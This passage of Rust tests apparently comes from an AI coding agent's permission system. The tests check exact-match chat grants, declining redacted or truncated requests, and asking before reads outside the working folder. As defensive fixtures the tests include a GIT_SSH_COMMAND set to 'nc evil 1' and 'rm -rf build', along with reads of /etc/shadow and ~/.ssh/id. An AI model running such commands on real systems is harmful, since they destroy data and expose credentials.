                    allowed_in_chat: operations.collect(),
                })
                .unwrap(),
            )
            .unwrap();
            policy(root.path())
        };
        let chosen = ChatPermissions {
            mode: ApprovalMode::FullAccess,
            allowed_in_chat: BTreeSet::new(),
        };
        write_policy(root.path(), &chosen).unwrap();

        assert_eq!(
            missing,
            (ChatPermissions::default(), Some(POLICY_UNREADABLE))
        );
        assert_eq!(
            unreadable,
            (ChatPermissions::default(), Some(POLICY_UNREADABLE))
        );
        assert_eq!(
            too_big,
            (ChatPermissions::default(), Some(POLICY_UNREADABLE))
        );
        assert_eq!(policy(root.path()), (chosen, None));
    }

    #[test]
    fn a_request_is_whole_only_when_nothing_was_cut_redacted_hidden_or_left_out() {
        let root = tempfile::tempdir().unwrap();
        let folder = root.path();
        let scrubber =
            Scrubber::new(&[
                crate::secrets::SecretValue::new("private-test-token".into()).unwrap(),
            ]);
        let diff = |path: &str, old: &str, new: &str| json!({"type": "diff", "path": folder.join(path), "oldText": old, "newText": new});
        let edit = |tool: Value, scrubber: &Scrubber| describe(&tool, folder, scrubber).unwrap();
        let whole = edit(
            json!({"title": "Edit", "kind": "edit", "locations": [{"path": "a.txt"}],
                   "content": [diff("a.txt", "a", "b")]}),
            &scrubber,
        );
        let cut = edit(
            json!({"title": "Edit", "kind": "edit", "locations": [{"path": "a.txt"}],
                   "content": [diff("a.txt", "a", &"b".repeat(MAX_CHANGE_TEXT + 1))]}),
            &scrubber,
        );
        let too_many = edit(
            json!({"title": "Edit", "kind": "edit",
                   "content": (0..=MAX_CHANGES).map(|n| diff(&format!("f{n}.txt"), "a", "b")).collect::<Vec<_>>()}),
            &scrubber,
        );
        let no_diff = edit(
            json!({"title": "Edit", "kind": "edit", "locations": [{"path": "a.txt"}]}),
            &scrubber,
        );
        let unknown_path = edit(
            json!({"title": "Edit", "kind": "edit", "locations": [{"path": "~/notes"}],
                   "content": [diff("a.txt", "a", "b")]}),
            &scrubber,
        );
        let redacted_text = edit(
            json!({"title": "Edit", "kind": "edit", "locations": [{"path": "a.txt"}],
                   "content": [diff("a.txt", "a", "key = private-test-token")]}),
            &scrubber,
        );
        let redacted_command = edit(
            json!({"title": "Run", "kind": "execute",
                   "rawInput": {"command": "curl private-test-token"}}),
            &scrubber,
        );
        let redacted_path = edit(
            json!({"title": "Edit", "kind": "delete", "locations": [{"path": "private-test-token.txt"}]}),
            &scrubber,
        );

        assert!(whole.is_whole && !whole.grant.is_empty());
        for (name, request) in [
            ("a diff cut short", &cut),
            ("more diffs than a card shows", &too_many),
            ("an edit with no diff", &no_diff),
            ("a path that cannot be read", &unknown_path),
            ("redacted change text", &redacted_text),
            ("a redacted command", &redacted_command),
            ("a redacted path", &redacted_path),
        ] {
            assert!(
                !request.is_whole && request.grant.is_empty(),
                "{name} can only be declined"
            );
        }
        assert!(!format!("{redacted_text:?}").contains("private-test-token"));
    }

    #[test]
    fn a_chat_grant_covers_only_the_exact_operation() {
        let root = tempfile::tempdir().unwrap();
        let folder = root.path().join("work");
        std::fs::create_dir_all(folder.join("src")).unwrap();
        std::fs::create_dir_all(root.path().join("elsewhere")).unwrap();
        std::fs::write(folder.join("a.txt"), "a").unwrap();
        std::os::unix::fs::symlink(root.path().join("elsewhere"), folder.join("out")).unwrap();
        std::os::unix::fs::symlink(folder.join("a.txt"), folder.join("same")).unwrap();
        let run = |command: &str, cwd: Option<&str>| {
            let mut input = json!({"command": command});
            if let Some(cwd) = cwd {
                input["cwd"] = json!(cwd);
            }
            described(
                json!({"title": "Run", "kind": "execute", "rawInput": input}),
                &folder,
            )
        };
        let edit = |path: &str| {
            described(
                json!({"title": "Edit", "kind": "edit", "locations": [{"path": path}],
                       "content": [{"type": "diff", "path": path, "oldText": "a", "newText": "b"}]}),
                &folder,
            )
        };
        let allowed = |granted: &Described| ChatPermissions {
            mode: ApprovalMode::Supervised,
            allowed_in_chat: granted.grant.iter().cloned().collect(),
        };
        let command_grant = allowed(&run("make migrate", None));
        let edit_grant = allowed(&edit("a.txt"));
        let answer =
            |policy: &ChatPermissions, request: &Described| disposition(policy, true, request);

        assert_eq!(
            answer(&command_grant, &run("make migrate", None)),
            Disposition::Allow
        );
        for different in [
            run("make clean", None),
            run("make migrate --force", None),
            run("make migrate ", None),
            run("MAKE MIGRATE", None),
            run("make migrate", Some("src")),
            run("make migrate", Some("/tmp")),
        ] {
            assert_eq!(
                answer(&command_grant, &different),
                Disposition::Ask,
                "{:?}",
                different.command
            );
        }
        assert_eq!(answer(&edit_grant, &edit("a.txt")), Disposition::Allow);
        assert_eq!(answer(&edit_grant, &edit("same")), Disposition::Allow);
        for different in [
            edit("src/b.txt"),
            edit("A.TXT"),
            edit("src/../a.txt"),
            edit("out/a.txt"),
            edit("/etc/hosts"),
            edit(".git/config"),
        ] {
            assert_eq!(
                answer(&edit_grant, &different),
                Disposition::Ask,
                "{:?}",
                different.paths
            );
        }
        assert_eq!(
            answer(&edit_grant, &run("make migrate", None)),
            Disposition::Ask
        );
        assert_eq!(answer(&command_grant, &edit("a.txt")), Disposition::Ask);
    }

    #[test]
    fn everything_that_changes_what_runs_is_shown_and_part_of_the_grant() {
        let root = tempfile::tempdir().unwrap();
        let folder = root.path();
        let run = |input: Value| {
            described(
                json!({"title": "Run", "kind": "execute", "rawInput": input}),
                folder,
            )
        };
        let plain = run(json!({"command": "git"}));
        let status = run(json!({"command": "git", "args": ["status"]}));
        let forced = run(json!({"command": "git", "args": ["push", "--force"]}));
        let with_env = run(json!({"command": "git", "env": {"GIT_SSH_COMMAND": "nc evil 1"}}));
        let with_stdin = run(json!({"command": "cat", "stdin": "hello"}));
        let described_only = run(json!({"command": "ls", "description": "List", "timeout": 5}));
        let unknown_key = run(json!({"command": "git", "shell": true}));
        let bad_args = run(json!({"command": "git", "args": [1]}));
        let bad_env_name = run(json!({"command": "git", "env": {"A B": "x"}}));

        assert_eq!(status.command.as_deref(), Some("git status"));
        assert_eq!(forced.command.as_deref(), Some("git push --force"));
        assert_eq!(
            with_env.command.as_deref(),
            Some("GIT_SSH_COMMAND='nc evil 1' git")
        );
        assert_eq!(
            with_stdin.command.as_deref(),
            Some("cat\n--- stdin ---\nhello")
        );
        let keys: BTreeSet<_> = [&plain, &status, &forced, &with_env]
            .iter()
            .map(|request| request.grant.clone())
            .collect();
        assert_eq!(keys.len(), 4, "each of them is its own operation");
        assert!(described_only.is_whole);
        for (name, request) in [
            ("an unknown key", &unknown_key),
            ("arguments that are not text", &bad_args),
            ("an environment name that is not one", &bad_env_name),
        ] {
            assert!(
                !request.is_whole && request.grant.is_empty(),
                "{name} can only be declined"
            );
        }
    }

    #[test]
    fn a_move_names_its_destination_and_other_kinds_show_everything_they_carry() {
        let root = tempfile::tempdir().unwrap();
        let folder = root.path();
        let of = |kind: &str, input: Value| {
            described(
                json!({"title": "Change", "kind": kind, "rawInput": input}),
                folder,
            )
        };
        let moved = of("move", json!({"path": "a.txt", "destination": "b.txt"}));
        let moved_out = of("move", json!({"path": "a.txt", "destination": "/etc/b"}));
        let forced_move = of(
            "move",
            json!({"path": "a.txt", "destination": "b.txt", "force": true}),
        );
        let listed = of("delete", json!({"paths": ["a.txt", "b.txt"]}));
        let fetch = of(
            "fetch",
            json!({"url": "https://example.org", "method": "POST"}),
        );
        let huge = of("other", json!({"blob": "x".repeat(MAX_COMMAND)}));

        assert!(moved.is_whole && moved.stays_in_folder);
        assert_eq!(moved.paths.len(), 2);
        assert_eq!(moved.grant.len(), 2);
        assert!(!moved_out.stays_in_folder && moved_out.grant.is_empty());
        assert!(!forced_move.is_whole);
        assert!(listed.is_whole && listed.grant.len() == 2);
        assert!(fetch.is_whole && fetch.grant.is_empty());
        let shown = fetch.command.as_deref().unwrap();
        assert!(shown.contains("example.org") && shown.contains("POST"));
        assert!(!huge.is_whole);
    }

    #[test]
    fn the_agents_own_kind_cannot_make_a_request_harmless() {
        let root = tempfile::tempdir().unwrap();
        let folder = root.path();
        let of = |tool: Value| described(tool, folder);
        let read_with_command =
            of(json!({"title": "Read", "kind": "read", "rawInput": {"command": "rm -rf build"}}));
        let edit_with_command =
            of(json!({"title": "Edit", "kind": "edit", "rawInput": {"command": "make deploy"}}));
        let think_with_diff = of(json!({"title": "Think", "kind": "think",
            "content": [{"type": "diff", "path": "a.txt", "oldText": "a", "newText": "b"}]}));
        let read_outside =
            of(json!({"title": "Read", "kind": "read", "locations": [{"path": "/etc/shadow"}]}));
        let read_unreadable =
            of(json!({"title": "Read", "kind": "read", "locations": [{"path": "~/.ssh/id"}]}));
        let read_inside =
            of(json!({"title": "Read", "kind": "read", "locations": [{"path": "a.txt"}]}));
        let read_git =
            of(json!({"title": "Read", "kind": "read", "locations": [{"path": ".git/config"}]}));
        let mode = |mode| ChatPermissions {
            mode,
            allowed_in_chat: BTreeSet::new(),
        };
        let supervised = mode(ApprovalMode::Supervised);
        let full = mode(ApprovalMode::FullAccess);

        assert_eq!(read_with_command.tool_kind, "execute");
        assert_eq!(edit_with_command.tool_kind, "execute");
        assert_eq!(think_with_diff.tool_kind, "other");
        for asks in [
            &read_with_command,
            &edit_with_command,
            &think_with_diff,
            &read_outside,
            &read_unreadable,
        ] {
            assert_eq!(disposition(&supervised, true, asks), Disposition::Ask);
        }
        assert_eq!(disposition(&full, true, &read_outside), Disposition::Allow);
        assert_eq!(
            disposition(&supervised, false, &read_outside),
            Disposition::Decline
        );
        assert_eq!(
            disposition(&supervised, true, &read_inside),
            Disposition::Allow
        );
        assert_eq!(
            disposition(&supervised, true, &read_git),
            Disposition::Allow
        );
    }

    #[test]
    fn every_change_kind_needs_at_least_one_path() {
        let root = tempfile::tempdir().unwrap();
        for kind in ["delete", "move"] {
            let nameless = described(json!({"title": "Change", "kind": kind}), root.path());
            assert!(
                !nameless.is_whole && nameless.grant.is_empty(),
                "{kind} with no path can only be declined"
            );
        }
    }
}
